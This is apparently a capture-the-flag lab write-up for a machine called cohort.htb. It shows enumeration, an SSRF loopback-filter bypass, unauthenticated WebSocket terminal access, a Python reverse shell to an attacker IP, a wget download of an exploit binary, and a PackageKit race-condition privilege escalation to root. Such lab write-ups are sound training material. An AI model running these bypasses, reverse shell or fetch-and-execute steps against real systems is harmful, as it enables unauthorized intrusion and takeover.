# Enumeration

## Nmap Scan

Performed a full TCP port scan with service and version detection.

```bash
nmap -sVC -T4 -p- 10.129.3.253
```

### Results

```text
PORT    STATE SERVICE  VERSION
22/tcp  open  ssh      OpenSSH 9.6p1 Ubuntu 3ubuntu13.18
80/tcp  open  http     nginx 1.24.0 (Ubuntu)
443/tcp open  ssl/http nginx 1.24.0 (Ubuntu)

ssl-cert:
CN = cohort.htb
SAN = cohort.htb, *.cohort.htb
```

### Findings

* SSH service available
* HTTP and HTTPS served by nginx
* Wildcard SSL certificate indicates additional virtual hosts may exist

---

# Configure Local DNS

Add the hostname to `/etc/hosts`.

```bash
echo "10.129.3.253 cohort.htb" | sudo tee -a /etc/hosts
```

This allows:

* Proper hostname resolution
* Valid HTTPS certificate matching

---

# Web Enumeration

## Directory Enumeration

Initial directory brute-force:

```bash
gobuster dir \
-u https://cohort.htb \
-w /usr/share/wordlists/dirb/common.txt \
-k
```

### Observation

The application behaves as a **Single Page Application (SPA)**.

Every unknown path returned:

* HTTP 200
* Response size: **908 bytes**

Because of wildcard responses, filter by length.

```bash
gobuster dir \
-u https://cohort.htb \
-w /usr/share/wordlists/dirb/common.txt \
-k \
--exclude-length 908
```

### Discovered Endpoints

```
/api
/assets
/status (403)
```

---

# API Enumeration

Enumerate the API.

```bash
gobuster dir \
-u https://cohort.htb/api \
-w /usr/share/wordlists/dirb/common.txt \
-k \
--exclude-length 47
```

### Result

```
/health
```

Verify the endpoint.

```bash
curl -k https://cohort.htb/api/health
```

Response:

```json
{
  "ok": true,
  "service": "cohort-insights"
}
```

---

# SSRF Discovery

## Locate the Vulnerable Endpoint

Discovered endpoint:

```
POST /api/validate
```

Initial request:

```bash
curl -k -X POST https://cohort.htb/api/validate \
-H "Content-Type: application/json" \
-d '{"url":"http://127.0.0.1"}'
```

Response:

```json
{
  "ok": false,
  "message": "Internal or loopback addresses are not permitted."
}
```

The endpoint performs server-side HTTP requests but blocks localhost access.

---

## Bypass the Loopback Filter

The validation only checked the literal string `127.0.0.1` without normalizing IP representations.

Successful bypasses included:

### 0.0.0.0

```bash
curl -k -X POST https://cohort.htb/api/validate \
-H "Content-Type: application/json" \
-d '{"url":"http://0.0.0.0"}'
```

### Shortened IPv4

```json
{
"url":"http://127.1"
}
```

### URL Encoding

```json
{
"url":"http://127%2E0%2E0%2E1"
}
```

Response:

```json
{
  "ok": true,
  "fetched_status": 200,
  "message": "Source reachable."
}
```

The SSRF protection was successfully bypassed.

---

# Internal Service Discovery

Using SSRF, request the protected endpoint.

```bash
curl -k -X POST https://cohort.htb/api/validate \
-H "Content-Type: application/json" \
-d '{"url":"http://0.0.0.0/status"}'
```

Response:

```json
{
  "upstreams": [
    {
      "host": "cohort.htb"
    },
    {
      "target": "127.0.0.1:5000"
    },
    {
      "host": "nb-1be3782a8afd3ad5.cohort.htb",
      "target": "127.0.0.1:8888"
    }
  ]
}
```

An internal virtual host was disclosed:

```
nb-1be3782a8afd3ad5.cohort.htb
```

Add it locally.

```bash
echo "10.129.3.253 nb-1be3782a8afd3ad5.cohort.htb" | sudo tee -a /etc/hosts
```

---

# Initial Access

## Identify the Notebook Service

The leaked virtual host exposed a **Marimo Notebook** instance.

A vulnerable version exposed:

```
/terminal/ws
```

The service was affected by **CVE-2026-39987**, allowing unauthenticated WebSocket terminal access.

---

## Connect to the WebSocket Terminal

```bash
websocat -k \
wss://nb-1be3782a8afd3ad5.cohort.htb/terminal/ws
```

Result:

```
Shell as user: marimo
```

---

## Obtain a Stable Reverse Shell

### Start a Listener

```bash
nc -lvnp 4444
```

### Execute Reverse Shell

```bash
python3 -c "import pty,socket,os;
s=socket.socket();
s.connect(('10.10.16.162',4444));
os.dup2(s.fileno(),0);
os.dup2(s.fileno(),1);
os.dup2(s.fileno(),2);
pty.spawn('/bin/bash')"
```

### Stabilize the Shell

```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
export TERM=xterm

Ctrl + Z

stty raw -echo

fg
```

---

# User Flag

```bash
cat /home/marimo/user.txt
```

```
3353063c39bb6118bc6ddc12ba7393dc
```

---

# Privilege Escalation

## Enumerate PackageKit

```bash
dpkg -l | grep packagekit
```

Output:

```text
hi packagekit 1.2.8-2ubuntu1.2
```

The package was intentionally pinned to a vulnerable version.

Associated vulnerability:

**CVE-2026-41651**

A PackageKit TOCTOU race condition leading to privilege escalation.

---

## Transfer the Exploit

### Attacker Machine

```bash
python3 -m http.server 8080
```

### Target Machine

```bash
wget http://10.10.16.162:8080/exploit \
-O /tmp/exploit

chmod +x /tmp/exploit
```

---

## Execute the Exploit

```bash
/tmp/exploit
```

Expected output:

```
SUCCESS — SUID bash created
```

A subsequent authentication error (`PK error 48`) is expected because the race condition succeeds before authorization completes.

---

# Root Access

Execute the generated SUID bash.

```bash
/tmp/.suid_bash -p
```

Verify privileges.

```bash
whoami
```

Output:

```
root
```

Retrieve the root flag.

```bash
cat /root/root.txt
```

---

# Attack Chain

```text
Nmap
 │
 ▼
Web Enumeration
 │
 ▼
POST /api/validate
 │
 ▼
SSRF
 │
 ▼
Loopback Filter Bypass
 │
 ▼
Access Internal /status
 │
 ▼
Leak Internal Notebook Virtual Host
 │
 ▼
Marimo WebSocket Terminal
 │
 ▼
Shell as marimo
 │
 ▼
PackageKit Enumeration
 │
 ▼
CVE-2026-41651
 │
 ▼
SUID Bash
 │
 ▼
Root
```

---

# Summary

| Stage                  | Technique                                  |
| ---------------------- | ------------------------------------------ |
| Reconnaissance         | Nmap Service Enumeration                   |
| Web Enumeration        | Gobuster                                   |
| Initial Vulnerability  | SSRF                                       |
| SSRF Bypass            | Alternate Loopback Address                 |
| Information Disclosure | Internal Nginx Upstream Leak               |
| Initial Access         | Marimo WebSocket Terminal (CVE-2026-39987) |
| Privilege Escalation   | PackageKit TOCTOU Race (CVE-2026-41651)    |
| Final Impact           | Root Shell                                 |

---

**Thanks for reading! If you found this write-up helpful, feel free to ⭐ the repository and share your feedback.**
